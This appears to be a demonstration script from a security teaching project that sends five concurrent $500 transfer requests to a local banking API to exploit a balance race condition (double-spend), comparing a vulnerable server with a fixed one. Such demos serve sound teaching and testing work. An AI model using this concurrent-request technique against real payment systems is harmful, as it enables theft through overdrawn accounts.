const isSecure = process.argv.includes('--secure');
const BASE_URL = isSecure ? 'http://localhost:3001' : 'http://localhost:3000';
const MODE_LABEL = isSecure ? 'SECURE (port 3001)' : 'VULNERABLE (port 3000)';

async function runDemo() {
  console.log('======================================================================');
  console.log(' FLAW 6 ATTACK: Balance Race Condition (TOCTOU / Double-Spend)');
  console.log(` Target: ${MODE_LABEL}  ->  ${BASE_URL}`);
  console.log('======================================================================\n');

  const resetRes = await fetch(`${BASE_URL}/api/v2/reset`, { method: 'POST' });
  const resetData = await resetRes.json();

  console.log('[ SETUP ] Balances after reset:');
  resetData.accounts.forEach((acc) => console.log(`  Account ${acc.id} - ${acc.owner.padEnd(6)}: $${acc.balance}`));

  console.log('\n[ ATTACK ] Sending 5 concurrent $500 transfer requests (Alice -> Bob)...\n');

  const requests = Array.from({ length: 5 }, (_, idx) =>
    fetch(`${BASE_URL}/api/v2/transfer`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ from_id: 1, to_id: 2, amount: 500 })
    }).then(async (res) => ({ index: idx + 1, status: res.status, data: await res.json() }))
  );

  const results = await Promise.all(requests);

  console.log('[ RESULTS ] Individual transfer outcomes:');
  let successCount = 0;
  for (const r of results) {
    if (r.status === 200) {
      successCount++;
      console.log(`  Request ${r.index}: SUCCESS   balance_before=$${r.data.balance_before}   balance_after=$${r.data.balance_after}`);
    } else {
      console.log(`  Request ${r.index}: BLOCKED   ${r.data.error}`);
    }
  }

  const finalRes = await fetch(`${BASE_URL}/api/v2/accounts`);
  const finalData = await finalRes.json();
  const alice = finalData.accounts.find((a) => a.id === 1);
  const bob = finalData.accounts.find((a) => a.id === 2);

  console.log('\n[ FINAL BALANCES ]');
  console.log(`  Alice  (started $500)  ->  $${alice.balance}`);
  console.log(`  Bob    (started $100)  ->  $${bob.balance}`);
  console.log(`  Successful transfers : ${successCount} of 5 (expected: 1)\n`);

  if (!isSecure && successCount > 1) {
    console.log(`[!!!] EXPLOIT SUCCESSFUL: Alice balance is NEGATIVE ($${alice.balance})!`);
    console.log('      Run next: npm run demo:flaw6:secure');
  } else if (isSecure && successCount === 1 && alice.balance === 0 && bob.balance === 600) {
    console.log('[OK]  RACE CONDITION BLOCKED: Only 1 transfer succeeded; Alice=$0, Bob=$600.');
  }
  console.log('======================================================================\n');
}

runDemo().catch((err) => console.error('[ERROR] Server not running:', err.message));
